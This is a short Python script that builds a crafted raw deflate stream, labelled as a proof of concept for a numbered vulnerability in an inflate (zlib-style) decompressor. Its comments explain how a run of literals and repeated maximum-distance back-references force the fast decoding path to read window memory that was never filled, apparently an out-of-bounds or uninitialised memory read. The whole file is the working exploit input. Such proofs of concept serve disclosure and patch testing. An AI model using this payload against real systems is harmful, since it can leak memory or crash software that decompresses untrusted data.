from zforge import BackRef, Literal, ZBuilder

poc_2026_28920 = (
    ZBuilder(fmt="raw")
    .add_fixed_block(
        # Fill Call 1's 4,096 B buffer so updatewindow() allocates the 32 KB window (whave=4096),
        # plus 1 extra literal to park Call 2 in `case LIT:` and enter inflate_fast (not slow path).
        [Literal(ord("1"))] * 4097

        # With distance == win_size (32,768), match_pos = 4096 + dst_available:
        # repeating the same pair walks contiguously across window[4097..7966] (3,870 B).
        + [BackRef(258, 32768)] * 15

        # Pad avail_in >= 25 B (INFLATE_MIN_INPUT) through Pair 15 so inflate_fast runs
        # instead of the slow-path check (20 literals fail).
        + [Literal(ord("2"))] * 21,
        final=True,
    )
    .build()
)
